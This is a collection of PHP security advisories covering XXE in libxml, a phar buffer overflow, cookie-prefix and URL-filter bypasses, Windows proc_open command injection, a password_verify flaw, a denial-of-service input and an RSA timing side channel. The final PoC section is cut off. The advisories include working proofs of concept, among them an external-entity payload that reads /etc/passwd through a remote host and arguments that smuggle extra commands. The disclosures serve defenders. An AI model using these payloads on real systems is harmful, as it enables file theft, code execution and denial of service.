- Affected /: vulnerable < 8.0.30 patched 8.0.30
- Credits: nickvergessen, bkatapi

### Summary
After working on the issue some days, we more and more come to the assumption, that the actual issue is lower in the stack than the Nextcloud Server's PHP code. We were able to isolate it to a few lines of plain PHP code (but seemling only after performing a "Nextcloud login")

### Details
After working on the issue some days, we more and more come to the assumption, that the actual issue is lower in the stack than the Nextcloud Server's PHP code. We were able to isolate it to a few lines of plain PHP code (but seemling only after performing a "Nextcloud login"), see POC below.


#### Randomness

The behaviour seems to depend on some "random" factors. A suggestion at the moment is that it's working on the first run in a PHP/Apache process more often then on reused.

- We **were never able** to produce it on Nginx with PHP-FPM
- We **were never able** to produce it on CLI
- We **were able** to reproduce it with latest maintenance versions of PHP 8.0, 8.1 and 8.2 together with Apache2 on Debian
- We **were unable** to reproduce it with latest maintenance versions of PHP using Apache2 on Ubuntu, but the original reporter seems to be running on Ubuntu.

We are sorry that we are unable to give a clearer indication here, but think that the issue is to critical to ignore or keep to ourselves, just because we fail to give clear reproduction systems, because to us it seems like any system consuming XML is affected.

The most reliable system to reproduce it on is our "Developer Docker": https://github.com/juliushaertl/nextcloud-docker-dev/#standalone-containers but that comes with quite some overhead. The enabled PHP modules and PHPINFO output is available here https://gist.github.com/juliushaertl/b458983b5fe87b31bd98ff2dc2468e97 On that system a Nextcloud user admin with password admin is automatically created and the attack can then be executed with a PROPFIND against the dav endpoint:

```
PROPFIND /remote.php/dav/files/<username>/

<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY % remote SYSTEM "https://bin.icewind.me/r/p0gzLJ"> %remote; %intern; n%trick;]>
<d:propfind  xmlns:d="DAV:" xmlns:oc="http://owncloud.org/ns">
  <d:prop>
    <oc:fileid />
  </d:prop>
</d:propfind>
```

We hope that you can shed light on the situation, to help keeping the PHP world secure, by either confirm there is an issue somewhere inside PHP, libxml2, Apache2 or something else, or pointing us to something that brings clearness why it only happens sometimes.

### PoC

```php
<?php
$xml= "<?xml version='1.0' encoding='utf-8' ?><!DOCTYPE root [<!ENTITY % remote SYSTEM \"https://bin.icewind.me/r/p0gzLJ\"> %remote; %intern; %trick;]><D:propfind xmlns:D='DAV:'><D:allprop/></D:propfind>";
libxml_use_internal_errors(true);
$dom = new DOMDocument();
$dom->loadXML($xml);
echo $dom->textContent;
foreach (libxml_get_errors() as $error) {
		var_dump($error);
}
```

If you don't want to run code from our servers, you can replace `https://bin.icewind.me/r/p0gzLJ` with a link of your own, and make it serve the following content:

```xml
<!ENTITY % payload SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
<!ENTITY % intern "<!ENTITY &#37; trick SYSTEM 'file://WOOT%payload;WOOT'>">
```

The problem we are now facing is the following:

In most cases we correctly receive:

```
PEReference: %intern; not found on line …, column …
```

the reporter mentioned that when this happens we should try to run it multiple times, and indeed on some systems we received a different response after some runs:

```
WOOT{{base64 encoded content of /etc/passwd}}WOOT
```

### Mitigation

Our current "fix" to the problem is to set an external entity loader (although it's disabled by default and never enabled actively on our side)

```php
libxml_set_external_entity_loader(function () { return null; });
```

In most cases that leaves the response unchanged with:

```
PEReference: %intern; not found on line …, column …
```

But in "successful" cases it now only responds with the following instead of the base64 encoded password file:

```
Failed to load external entity "NULL" on line 0, column 0
```

Interestingly setting the entity loader to null is **not** enough and still leaves the system vulnerable:

```php
libxml_set_external_entity_loader(null);
```

### Impact
* What: The result is a XXE with potential to escalate into a RCE
* Who: Every application/library/server that is parsing/interacting with XML documents


## GHSA-jqcx-ccgc-xwhv — Buffer overflow and overread in phar_dir_read()
- CVE: CVE-2023-3824 | Severity: critical | CVSS: 9.4 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L` | CWE: CWE-120, CWE-121, CWE-122, CWE-126
- Published: 2023-08-05T04:14:59Z | URL: https://github.com/php/php-src/security/advisories/GHSA-jqcx-ccgc-xwhv
- Affected /: vulnerable < 8.0.30 patched 8.0.30
- Credits: ndossche

### Summary

Buffer mismanagement in `phar_dir_read()` causes a buffer overflow and a buffer overread later.

### Details

https://github.com/php/php-src/blob/be71cadc2f899bc39fe27098042139392e2187db/ext/phar/dirstream.c#L89C1-L116

There are few issues here:
* The if check `to_read == 0 || count < ZSTR_LEN(str_key)` is not right.
  In particular, if this is false we know that `count >= ZSTR_LEN(str_key)`.
  Furthermore, because of `to_read = MIN(ZSTR_LEN(str_key), count);` we now actually have: `to_read == ZSTR_LEN(str_key)`.
  If we have a filename length (i.e. `ZSTR_LEN(str_key)`) equal to `sizeof(php_stream_dirent)`, then we get `ZSTR_LEN(str_key) == count == to_read == sizeof(php_stream_dirent)`.
  
  Take a look now at this line: `((php_stream_dirent *) buf)->d_name[to_read + 1] = '\0';`.
  Assume `sizeof(php_stream_dirent)` is 4096 like on most Linuxes. Then we write at offset 4097, which is two bytes outside of `buf`.
  This line was actually supposed to use `to_read` instead of `to_read + 1`, because now even if it doesn't overflow, it does not properly NUL-terminate the filename. We're just lucky there's a memset above.
  Correcting that to use `to_read` doesn't solve the whole problem: it would still overflow because it will write at offset 4096 which is still outside `buf`.
  
  This means we have a stack information leak and a buffer write overflow.
  
* Both the `memset` and the return value assume that `count == sizeof(php_stream_dirent)`.
  In principle if there are any callers where that count is smaller, a buffer overflow occurs in the `memset`.
  However, inside PHP itself I did not find any such caller, but this may be a concern for third-party extensions.

### PoC

I created a reproducer using PHP-8.0 with these configure flags: `./configure --enable-debug --disable-all --enable-phar --with-valgrind` using compiler `gcc (GCC) 13.1.1 20230429`.

Create the malicious Phar file using:

```php
<?php
$phar = new Phar('myarchive.phar');
$phar->startBuffering();
$phar->addFromString(str_repeat('A', PHP_MAXPATHLEN - 1).'B', 'This is the content of the file.');
$phar->stopBuffering();
?>
```

Trigger the buffer overflow and overread using this script:
```php
<?php
$handle = opendir("phar://./myarchive.phar");
$x = readdir($handle);
closedir($handle);

var_dump($x);
?>
```

If you run this in Valgrind, i.e. `valgrind ./sapi/cli/php trigger.php` you'll find two Valgrind complaints:
```
==42575== Conditional jump or move depends on uninitialised value(s)
==42575==    at 0x4847ED8: strlen (vg_replace_strmem.c:501)
==42575==    by 0x53BE9C: zif_readdir (dir.c:389)
==42575==    by 0x6D05C4: ZEND_DO_ICALL_SPEC_RETVAL_USED_HANDLER (zend_vm_execute.h:1295)
==42575==    by 0x742F7D: execute_ex (zend_vm_execute.h:55163)
==42575==    by 0x747848: zend_execute (zend_vm_execute.h:59523)
==42575==    by 0x696376: zend_execute_scripts (zend.c:1694)
==42575==    by 0x5F6D45: php_execute_script (main.c:2546)
==42575==    by 0x788A53: do_cli (php_cli.c:949)
==42575==    by 0x789ADB: main (php_cli.c:1337)
==42575== 
==42575== Syscall param write(buf) points to uninitialised byte(s)
==42575==    at 0x4AA2BC4: write (write.c:26)
==42575==    by 0x7875EA: sapi_cli_single_write (php_cli.c:261)
==42575==    by 0x78768D: sapi_cli_ub_write (php_cli.c:293)
==42575==    by 0x611034: php_output_op (output.c:1082)
==42575==    by 0x60F2B7: php_output_write (output.c:261)
==42575==    by 0x5B3B0D: php_var_dump (var.c:120)
==42575==    by 0x5B432A: zif_var_dump (var.c:218)
==42575==    by 0x6D031A: ZEND_DO_ICALL_SPEC_RETVAL_UNUSED_HANDLER (zend_vm_execute.h:1234)
==42575==    by 0x742F6D: execute_ex (zend_vm_execute.h:55159)
==42575==    by 0x747848: zend_execute (zend_vm_execute.h:59523)
==42575==    by 0x696376: zend_execute_scripts (zend.c:1694)
==42575==    by 0x5F6D45: php_execute_script (main.c:2546)
```

The first complaint is because the strlen() function overreads the d_name buffer because it isn't properly NUL-terminated.
The second one is because it writes the name using var_dump, and the name contains (uninitialized) stack data.
Valgrind won't complain about the stack buffer write overflow, but you can inspect the memory using gdb for example that a piece of the stack gets overwritten.

### Impact

Exploiting this is difficult to do and heavily depends on the application you're targetting, but possible in theory I think using a combination of stack info leaks and buffer write overflows. People who inspect contents of untrusted phar files could be affected.


## GHSA-wpj3-hf5j-x4v4 — __Host-/__Secure- cookie bypass due to partial CVE-2022-31629 fix
- CVE: CVE-2024-2756 | Severity: medium | CVSS: None `None` | CWE: CWE-20
- Published: 2024-04-11T17:12:53Z | URL: https://github.com/php/php-src/security/advisories/GHSA-wpj3-hf5j-x4v4
- Affected /: vulnerable > 8.1.11, < 8.1.28 patched 8.1.28
- Affected /: vulnerable < 8.2.18 patched 8.2.18
- Affected /: vulnerable < 8.3.5 patched 8.3.6
- Credits: lavish

### Summary
Due to an incomplete fix to CVE-2022-31629, network and same-site attackers can set a standard insecure cookie in the victim's browser which is treated as a `__Host-` or `__Secure-` cookie by PHP applications.

### Details
The vulnerability is identical to one previously described in https://bugs.php.net/bug.php?id=81727. Unfortunatly, since CVE-2022-31629 got only partially fixed in PHP >8.1.11, cookies starting with `_[Host-` are parsed by PHP applications as `__Host-`. Notice that I reported this vulnerability multiple times via email after the fix for CVE-2022-31629 landed (I am the original reporter of that CVE), but I guess that the message got lost.

### PoC
```sh
$ echo '<?php echo(json_encode($_COOKIE)); ?>' > x

$ docker run -p 8080:8080 --rm -v $(pwd):$(pwd) php:latest php -S 0.0.0.0:8080 $(pwd)/x

$ curl -b '_[Host-x=y' localhost:8080/x
{"__Host-x":"y"}
```

## GHSA-pc52-254m-w9w7 — Command injection via array-ish $command parameter of proc_open even if bypass_shell option enabled on Windows
- CVE: CVE-2024-1874 | Severity: critical | CVSS: 9.4 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L` | CWE: 
- Published: 2024-04-11T17:15:14Z | URL: https://github.com/php/php-src/security/advisories/GHSA-pc52-254m-w9w7
- Affected /: vulnerable < 8.1.28 patched  8.1.28
- Affected /: vulnerable < 8.2.18 patched 8.2.18
- Affected /: vulnerable < 8.3.5 patched 8.3.6
- Credits: Ry0taK

### Summary
**NOTE:** There are undergoing reports regarding the command injection when executing the batch file, and several programming languages are coordinating the disclosure date. If you decide to not consider this as a vulnerability, please do not disclose this behavior until the end of February. If the coordinated disclosure is needed, please let me know.

Due to the improper handling of command line arguments on Windows, maliciously crafted arguments can inject arbitrary commands even if the `bypass_shell` option is enabled.

### Details
`proc_open` executes external commands passed via its arguments. The documentation of this function [states the following](https://www.php.net/manual/en/function.proc-open.php):

```
As of PHP 7.4.0, the command may be passed as an array of command parameters. In this case, the process will be opened directly (without going through a shell) and PHP will take care of any necessary argument escaping. 
```

```
bypass_shell (windows only): bypass cmd.exe shell when set to true
```

However, when executing `.bat` or `.cmd` files, `CreateProcess` implicitly spawns `cmd.exe`, resulting in command line arguments being parsed in `cmd.exe` despite the documentation explicitly stating it doesn't spawn the shell.
While `proc_open` tries to escape the arguments, command prompts will not recognize `\` as the escape character. So, the following command line argument will spawn `calc.exe`:

``` batch
test.bat "\"&calc.exe"
```

### PoC
1. Save the following file as `test.bat`.
``` batch
echo hello
```
2. Save the following file as `test.php`
``` php
<?php
$descriptorspec = [STDIN, STDOUT, STDOUT];
$proc = proc_open(["test.bat", "\"&notepad.exe"], $descriptorspec, $pipes);
proc_close($proc);
```
3. Run it with PHP and confirm that `notepad.exe` is executed.

Alternatively, you can use the following PHP file to confirm that the `bypass_shell` option doesn't prevent this behavior.
``` php
<?php
$descriptorspec = [STDIN, STDOUT, STDOUT];
$proc = proc_open(["test.bat", "\"&notepad.exe"], $descriptorspec, $pipes, null, null, array("bypass_shell" => true));
proc_close($proc);
```

### Impact
This vulnerability allows malicious command line arguments to execute arbitrary commands if it's passed to `.bat` or `.cmd` through `proc_open`.
Since command line arguments are not expected to be parsed via the shell, it allows unexpected code execution.

## GHSA-h746-cjrr-wfmr — password_verify can erroneously return true, opening ATO risk
- CVE: CVE-2024-3096 | Severity: low | CVSS: None `None` | CWE: CWE-626
- Published: 2024-04-11T22:59:01Z | URL: https://github.com/php/php-src/security/advisories/GHSA-h746-cjrr-wfmr
- Affected /: vulnerable < 8.1.28 patched  8.1.28
- Affected /: vulnerable < 8.2.18 patched 8.2.18
- Affected /: vulnerable < 8.3.5 patched 8.3.6
- Credits: Firehed

### Summary
If a password stored with `password_hash` starts with a null byte (`\x00`), testing a blank string as the password via `password_verify` will incorrectly return `true`.

If a user were able to create a password with a leading null byte (unlikely, but syntactically valid), an attacker could trivially compromise the victim's account by attempting to sign in with a blank string.

### Details

```
$ php -v
PHP 8.3.2 (cli) (built: Jan 16 2024 13:46:41) (NTS)
Copyright (c) The PHP Group
Zend Engine v4.3.2, Copyright (c) Zend Technologies
    with Xdebug v3.3.0, Copyright (c) 2002-2023, by Derick Rethans
    with Zend OPcache v8.3.2, Copyright (c), by Zend Technologies
```

This appears to exist at least back to 8.1.0: https://3v4l.org/Z0pcl

### PoC
 $ cat pw_bug.php
```php
<?php

declare(strict_types=1);

$pw = "\x00\x30";
$hash = password_hash($pw, PASSWORD_DEFAULT);

assert(password_verify(password: 'wrong', hash: $hash) === false, 'Incorect password should not verify');
assert(password_verify(password: '', hash: $hash) === false, 'Blank password should not verify');
assert(password_verify(password: $pw, hash: $hash) === true, 'Correct password should verify');
assert(password_verify(password: strrev($pw), hash: $hash) === false, 'Reversed correct password not should verify');
```

$ php pw_bug.php
```
AssertionError: Blank password should not verify in .../pw_bug.php on line 9

Call Stack:
    0.0002     496408   1. {main}() .../pw_bug.php:0
    0.1998     496536   2. assert($assertion = FALSE, $description = 'Blank password should not verify') .../pw_bug.php:9
```

### Impact
Medium?

This could be catastrophic in the right circumstance, but the chance of that circumstance existing is extremely low. Typically a user would get blocked from setting a password containing (never mind starting with) binary data through input filtering and application-specific password rules. Similar rules are likely employed on the checking side, though usually less strict.

## GHSA-fjp9-9hwx-59fq — mb_encode_mimeheader runs endlessly for some inputs
- CVE: CVE-2024-2757 | Severity: high | CVSS: 7.5 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` | CWE: 
- Published: 2024-04-11T23:00:59Z | URL: https://github.com/php/php-src/security/advisories/GHSA-fjp9-9hwx-59fq
- Affected /: vulnerable < 8.3.5 patched 8.3.6
- Credits: BGehrels

### Summary
Certain inputs provided to mb_encode_mimeheader trigger an endless loop.

### Details
A discernible pattern has not yet been identified, but a specific string consistently reproduces the issue.

### PoC
In PHP 8.3.3, execute:
```
<?php
mb_internal_encoding('UTF-8');
mb_encode_mimeheader(",9868949,9868978,9869015,9689100,9869121,9869615,9870690,9867116,98558119861183. ", "utf-8", "B");
```
The mb_encode_mimeheader function seems to enter an infinite loop and fails to return.

### Impact
Given that this function is integral to numerous email processing routines, including those handling potentially untrusted user inputs, this vulnerability could be exploited for denial-of-service attacks. For instance, CakePHP 5 relies on this function to encode email subjects.
https://github.com/cakephp/cakephp/blob/5.x/src/Mailer/Message.php#L815

## GHSA-hh26-4ppw-5864 — PHP is vulnerable to the Marvin Attack
- CVE: CVE-2024-2408 | Severity: medium | CVSS: 5.9 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N` | CWE: CWE-208, CWE-327, CWE-385
- Published: 2024-06-06T21:17:06Z | URL: https://github.com/php/php-src/security/advisories/GHSA-hh26-4ppw-5864
- Affected php/php: vulnerable 8.2.12 patched 
- Credits: tomato42

### Summary

The implementation of RSA decryption with PKCS#1 v1.5 padding is vulnerable to a timing variant of the Bleichenabcher attack called the [Marvin Attack](https://people.redhat.com/~hkario/marvin/).


### Details

The timing of the [`openssl_private_decrypt()`](https://www.php.net/manual/en/function.openssl-private-decrypt.php) function depends on there being a message returned or not, that can be used as an oracle in a Bleichenbacher style attack. That in turn will allow decryption of captured ciphertexts or forging signatures using the key used in the decryption API.

Running PHP 8.2.12 with OpenSSL 3.1.4 on Archlinux.

By executing a test with 100k measurement per probe on an AMD Ryzen 5 5600X, with no special configuration, I've got the following statistically significant result:
```
Sign test mean p-value: 0.3491, median p-value: 0.266, min p-value: 2.097e-14
Friedman test (chisquare approximation) for all samples
p-value: 4.725229447597475e-40
Worst pair: 3(no_structure), 7(valid_192)
Mean of differences: 2.50389e-07s, 95% CI: -1.19522e-07s, 5.698823e-07s (±3.447e-07s)
Median of differences: 6.00000e-08s, 95% CI: 4.00000e-08s, 7.000000e-08s (±1.500e-08s)
Trimmed mean (5%) of differences: 8.20218e-08s, 95% CI: 4.41569e-08s, 1.135944e-07s (±3.472e-08s)
Trimmed mean (25%) of differences: 6.99484e-08s, 95% CI: 3.93115e-08s, 9.622458e-08s (±2.846e-08s)
Trimmed mean (45%) of differences: 5.62543e-08s, 95% CI: 3.89805e-08s, 7.136500e-08s (±1.619e-08s)
Trimean of differences: 7.22500e-08s, 95% CI: 4.50000e-08s, 9.200000e-08s (±2.350e-08s)
Layperson explanation: Definite side-channel detected, implementation is VULNERABLE
```
confidence intervals for the differences between samples:
![conf_interval_plot_trim_mean_45](https://user-images.githubusercontent.com/618246/287866510-e2c01394-a89f-4d15-94bf-0a2ae3ca35c6.png)

legend to the graph:
```
ID,Name
0,header_only
1,no_header_with_payload_48
2,no_padding_48
3,no_structure
4,signature_padding_8
5,valid_0
6,valid_48
7,valid_192
8,valid_246
9,valid_repeated_byte_payload_246_1
10,valid_repeated_byte_payload_246_255
11,zero_byte_in_padding_48_4
```
probes are explained in the [`step2.py`](https://github.com/tomato42/marvin-toolkit/blob/master/step2.py) script in the marvin-toolkit repo

### PoC

To reproduce the result, use the [marvin-toolkit](https://github.com/tomato42/marvin-toolkit).

Execute the step0.sh, step1.sh and step2-alt.sh (you may want to comment out generation of ciphertexts for 1024 and 4096 bit keys in the step2-alt.sh file).

After that, execute the reproducer capturing the timing of the ciphertexts:
```php
<?php

$privateKeyPath = 'rsa2048/pkcs8.pem';
$ciphertextPath = 'rsa2048_repeat/ciphers.bin';
$ciphertextSize = 256;
$timesPath = 'rsa2048_repeat/raw_times.csv';

$privateKey = openssl_pkey_get_private(file_get_contents($privateKeyPath), '');

if ($privateKey === false) {
    die('Failed to load private key');
}

$ciphertextHandle = fopen($ciphertextPath, 'rb');

if ($ciphertextHandle === false) {
    die('Failed to open ciphertext file');
}

$timesPath = fopen($timesPath, 'wt');

if ($timesPath === false) {
    die("Can't open output file");
}

if (!fwrite($timesPath, "raw_times\n")) {
    die("Can't write to output file");
}

while (!feof($ciphertextHandle)) {

    $encryptedData = fread($ciphertextHandle, $ciphertextSize);
    $decryptedData = null;

    $timeBefore = hrtime(true);

    $result = openssl_private_decrypt($encryptedData, $decryptedData, $privateKey);

    $timeAfter = hrtime(true);
    $timeDiff = $timeAfter - $timeBefore;
    if (!fwrite($timesPath, "{$timeDiff}\n")) {
        die("can't write to file");
    }

}

openssl_pkey_free($privateKey);
?>
```

Then extract the results based on order they've been executed:
```
PYTHONPATH=tlsfuzzer marvin-venv/bin/python3 tlsfuzzer/tlsfuzzer/extract.py -l rsa2048_repeat/log.csv -o rsa2048_repeat --raw-times rsa2048_repeat/raw_times.csv --clock-frequency 1000
```
(we specify clock frequency as 1000MHz as the script above is using ns resolution clock)

and run analysis:
```
PYTHONPATH=tlsfuzzer marvin-venv/bin/python3 tlsfuzzer/tlsfuzzer/analysis.py --verbose -o rsa2048_repeat
```

Detailed information about generated files is present in the [tlsfuzzer documentation](https://tlsfuzzer.readthedocs.io/en/latest/timing-analysis.html#interpreting-the-results). Therein are also instructions to improve quality of gathered data (useful for proving absence of a side-channel, as that requires collection of much larger sample sizes)

### Impact
All users of the RSA decryption API using it with the PKCS#1 v1.5 padding will be vulnerable to timing attacks.

## GHSA-w8qr-v226-r27w — Filter bypass in filter_var (FILTER_VALIDATE_URL)
- CVE: CVE-2024-5458 | Severity: medium | CVSS: 5.3 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N` | CWE: 
- Published: 2024-06-09T18:13:48Z | URL: https://github.com/php/php-src/security/advisories/GHSA-w8qr-v226-r27w
- Affected /: vulnerable 7.3.27 - 7.3.33, 7.4.15 - 7.4.33, 8.0.2 - 8.0.30, 8.1.0 - 8.1.28, 8.2.0 - 8.2.19, 8.3.0 - 8.3.7 patched 8.1.29, 8.2.20, 8.3.8.
- Credits: c01l

### Summary
An early-return in filter_var (FILTER_VALIDATE_URL) will result in invalid user information (username + password part of URLs) being treated as valid user information.

This causes the same problems as CVE-2020-7071, but with IPv6 host parts.

### Details
The function `php_filter_validate_url` in [php-src/ext/filter/logical_filters.c](https://github.com/php/php-src/blob/master/ext/filter/logical_filters.c) contains the logic for validating URLs.

For HTTP-IPv6 addresses the implementation contains an early return statement that results in further checks on the user_info being skipped.
The offending return statement is at: https://github.com/php/php-src/blob/master/ext/filter/logical_filters.c#L618

This results in invalid user information being passed as valid for URLs with IPv6 Hosts.

Fix: Restructuring the code to include the user_info checks if the IPv6-host part is correct.
This could be done by only return "SUCCESS" if the end of the function is reached.

### PoC

To prove the user info check was skipped I looked for a character that is not allowed in usernames. (Based on the validation code in `is_userinfo_valid`) 
I chose `[`.
The following statements show that the handling of the URLs is different if the "host" part of the URL is changed.

```php
var_dump(filter_var("http://t[est@127.0.0.1", FILTER_VALIDATE_URL));
var_dump(filter_var("http://t[est@[::1]", FILTER_VALIDATE_URL));
```
Output for 7.3.27 - 7.3.33, 7.4.15 - 7.4.33, 8.0.2 - 8.0.30, 8.1.0 - 8.1.28, 8.2.0 - 8.2.19, 8.3.0 - 8.3.7
```
bool(false)
string(18) "http://t[est@[::1]"
```
Output for 7.3.26, 7.4.14, 8.0.1 (CVE-2020-7071 was patched here!)
```
bool(false)
bool(false)
```
Output for 5.2.0 - 5.2.12, 5.3.0 - 5.3.1, 7.0.0 - 7.0.33, 7.1.0 - 7.1.33, 7.2.0 - 7.2.34, 7.3.0 - 7.3.25, 7.4.0 - 7.4.13, 8.0.0
```
string(22) "http://t[est@127.0.0.1"
string(18) "http://t[est@[::1]"
```
Output for 5.2.13 - 5.2.17, 5.3.2 - 5.3.29, 5.4.0 - 5.4.45, 5.5.0 - 5.5.38, 5.6.0 - 5.6.40
```
string(22) "http://t[est@127.0.0.1"
bool(false)
```

### Impact

This bug impacts users that expect only completely valid URLs to be returned by `filter_var` (FILTER_VALIDATE_URL).
As this function is meant to validate user supplied strings this will be exposed to raw user input often.

As this is almost the same vulnerability as CVE-2020-7071 this should also have a MEDIUM impact.

Related info:
Bugfix for invalid usernames: https://bugs.php.net/bug.php?id=77423 (contains another example POC)


## GHSA-9fcc-425m-g385 — bypass CVE-2024-1874
- CVE: CVE-2024-5585 | Severity: high | CVSS: 7.7 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:L` | CWE: CWE-78
- Published: 2024-06-09T18:37:46Z | URL: https://github.com/php/php-src/security/advisories/GHSA-9fcc-425m-g385
- Affected /: vulnerable 8.3.6 patched 8.1.29, 8.2.20, 8.3.8
- Credits: tianstcht

### Summary
same as CVE-2024-1874
> due to the improper handling of command line arguments on Windows, maliciously crafted arguments can inject arbitrary commands even if the bypass_shell option is enabled.

### Details
Add a space at the end of filename, others are the same as [CVE-2024-1874](https://github.com/php/php-src/security/advisories/GHSA-pc52-254m-w9w7)

### PoC
1. Save the following file as test.bat
```
echo hello
```

2. Save the following file as 1.php, **notiece the space at the end of argv-filename**
```
<?php
$descriptorspec = [STDIN, STDOUT, STDOUT];
$proc = proc_open(["test.bat ", "\"&notepad.exe"], $descriptorspec, $pipes, null, null, array("bypass_shell" => true));
proc_close($proc);
```

3. Run it with PHP and confirm that notepad.exe is popped up.

### Impact
Malicious command line arguments in windows platform


## GHSA-865w-9rf3-2wh5 — [PHP-FPM] Logs from childrens may be altered 
- CVE: CVE-2024-9026 | Severity: low | CVSS: 3.3 `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N` | CWE: CWE-117
- Published: 2024-09-27T17:50:07Z | URL: https://github.com/php/php-src/security/advisories/GHSA-865w-9rf3-2wh5
- Affected /: vulnerable < 8.1.30 patched 8.1.30
- Affected /: vulnerable < 8.2.24 patched 8.2.24
- Affected /: vulnerable < 8.3.12 patched 8.3.12
- Credits: Faeris95

### Summary
In PHP-FPM, when configured to catch workers output through `catch_workers_output = yes` configuration, it may be possible to pollute the final log with up to 4 characters from the `FPM_STDIO_CMD_FLUSH` macro, or remove up to 4 characters from the logs. Additionally, If PHP-FPM is configured to use a syslog, it seems that much more characters can be excluded from the logs, even though it has not been tested.

Note that this issue was found and reported as part of Quarkslab security audit on PHP-SRC with the OSTIF and PHP Foundation. 

### Details

The method `static void fpm_stdio_child_said` defined in `sapi/fpm/fpm/fpm_stdio.c` is responsible for parsing and writing the logs out from workers input.

The interesting part is the following : 
``` C
	while (1) {
stdio_read:
		in_buf = read(fd, buf, sizeof(buf) - 1);
		if (in_buf <= 0) { /* no data */
			if (in_buf == 0 || !PHP_IS_TRANSIENT_ERROR(errno)) {
				/* pipe is closed or error */
				read_fail = (in_buf < 0) ? in_buf : 1;
			}
			break;
		}
		start = 0;
		if (cmd_pos > 0) {
			if 	((sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos) <= in_buf &&
					!memcmp(buf, &FPM_STDIO_CMD_FLUSH[cmd_pos], sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos)) {
				zlog_stream_finish(log_stream);
				start = cmd_pos;
			} else {
				zlog_stream_str(log_stream, &FPM_STDIO_CMD_FLUSH[0], cmd_pos);
			}
			cmd_pos = 0;
		}
		for (pos = start; pos < in_buf; pos++) {
			switch (buf[pos]) {
				case '\n':
					zlog_stream_str(log_stream, buf + start, pos - start);
					zlog_stream_finish(log_stream);
					start = pos + 1;
					break;
				case '\0':
					if (pos + sizeof(FPM_STDIO_CMD_FLUSH) <= in_buf) {
						if (!memcmp(buf + pos, FPM_STDIO_CMD_FLUSH, sizeof(FPM_STDIO_CMD_FLUSH))) {
							zlog_stream_str(log_stream, buf + start, pos - start);
							zlog_stream_finish(log_stream);
							start = pos + sizeof(FPM_STDIO_CMD_FLUSH);
							pos = start - 1;
						}
					} else if (!memcmp(buf + pos, FPM_STDIO_CMD_FLUSH, in_buf - pos)) {
						cmd_pos = in_buf - pos;
						zlog_stream_str(log_stream, buf + start, pos - start);
						goto stdio_read;
					}
					break;
			}
		}
		if (start < pos) {
			zlog_stream_str(log_stream, buf + start, pos - start);
		}
	}
```

For each characters of `buf`, it is checked whether it is `\n` or `\0`. `\n` is used to indicate that the current line of log is terminated and can be written. `\0` is used to detect the `FPM_STDIO_CMD_FLUSH` macro characters sequence, defined as `\0fscf\0` and used to flush logs. It acts the same as `\n`.

If a `\0` character is encountered, and if the end of the buffer is reached before the full comparison with `FPM_STDIO_CMD_FLUSH` can be achieved, then the comparison is done with what is currently available: 

``` C
	} else if (!memcmp(buf + pos, FPM_STDIO_CMD_FLUSH, in_buf - pos)) {
		cmd_pos = in_buf - pos;
		zlog_stream_str(log_stream, buf + start, pos - start);
		goto stdio_read;
	}
```

If it matches, the number of characters that have already been checked is saved in `cmd_pos` and a `goto` statement bring the control flow back to the top of the loop so that the buffer can be filled again. After that, the comparison continues :

``` C
start = 0;
if (cmd_pos > 0) {
	if 	((sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos) <= in_buf &&
			!memcmp(buf, &FPM_STDIO_CMD_FLUSH[cmd_pos], sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos)) {
		zlog_stream_finish(log_stream);
		start = cmd_pos; // IT SHOULD BE sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos
	} else {
		zlog_stream_str(log_stream, &FPM_STDIO_CMD_FLUSH[0], cmd_pos);
	}
	cmd_pos = 0;
}
```

As `cmd_pos` is superior to 0, the comparison continues with the remaining characters to compare with. If it matches, the current buffer is written and flushed. The cursor is set to `cmd_pos` and the iteration on the buffer starts again. 
However, as is, the rest of the `FPM_STDIO_CMD_FLUSH` characters sequence is added to the next output, including the `\0` character, or, the first bytes of the next outputs are not included depending of the value of `cmd_pos`.

That is because `start` shouldn't be set to `cmd_pos` value, which correspond to the number of characters that have already been compared, from the previous buffer. It should be set to `sizeof(FPM_STDIO_CMD_FLUSH) - cmd_pos` instead.

Additionnally and more generally, if a null character is contained in the log and a syslog is configured, it appears that the final string to be written won't contains the characters after this null character. Indeed, logs are sent by calling `php_syslog(syslog_priorities[zlog_level], "%s", stream->buf.data);` from `zlog_stream_buf_append` defined as :
``` C
static ssize_t zlog_stream_buf_flush(struct zlog_stream *stream) /* {{{ */
{
	ssize_t written;

#ifdef HAVE_SYSLOG_H
	if (stream->use_syslog) {
		zlog_stream_buf_copy_char(stream, '\0');
		php_syslog(syslog_priorities[zlog_level], "%s", stream->buf.data);
		--stream->len;
	}
#endif

	if (external_logger != NULL) {
		external_logger(stream->flags & ZLOG_LEVEL_MASK,
				stream->buf.data + stream->prefix_len, stream->len - stream->prefix_len);
	}
	zlog_stream_buf_copy_char(stream, '\n');
	written = zlog_stream_direct_write(stream, stream->buf.data, stream->len);
	stream->len = 0;

	return written;
}
```
It seams pretty obvious that a null character will be treated as the end of the buffer regarding the following line : `		zlog_stream_buf_copy_char(stream, '\0');` which is called right before`php_syslog` is, and that the buffer data is passed as a parameter without any information on its length.

I anyway checked how the buffer was formatted and sent to the syslog server. The buffer and arguments are processed by `xbuf_format_converter` function defined in `/main/spprintf.c`, where, as expected,  the length of the argument is determined using `strlen` function, which will stops on `\0` :

``` C
					case 's':
					s = va_arg(ap, char *);
					if (s != NULL) {
						if (!adjust_precision) {
							s_len = strlen(s);
						} else {
							s_len = zend_strnlen(s, precision);
						}
					} else {
						s = S_NULL;
						s_len = S_NULL_LEN;
					}
					pad_char = ' ';
					break;
```

Note that some prerequisites may be needed in order to exploit this vulnerability from the outside world. Auditing the communications between PHP-FPM Master and its workers was one of the asked key tasks regarding Quarkslab audit.

### PoC
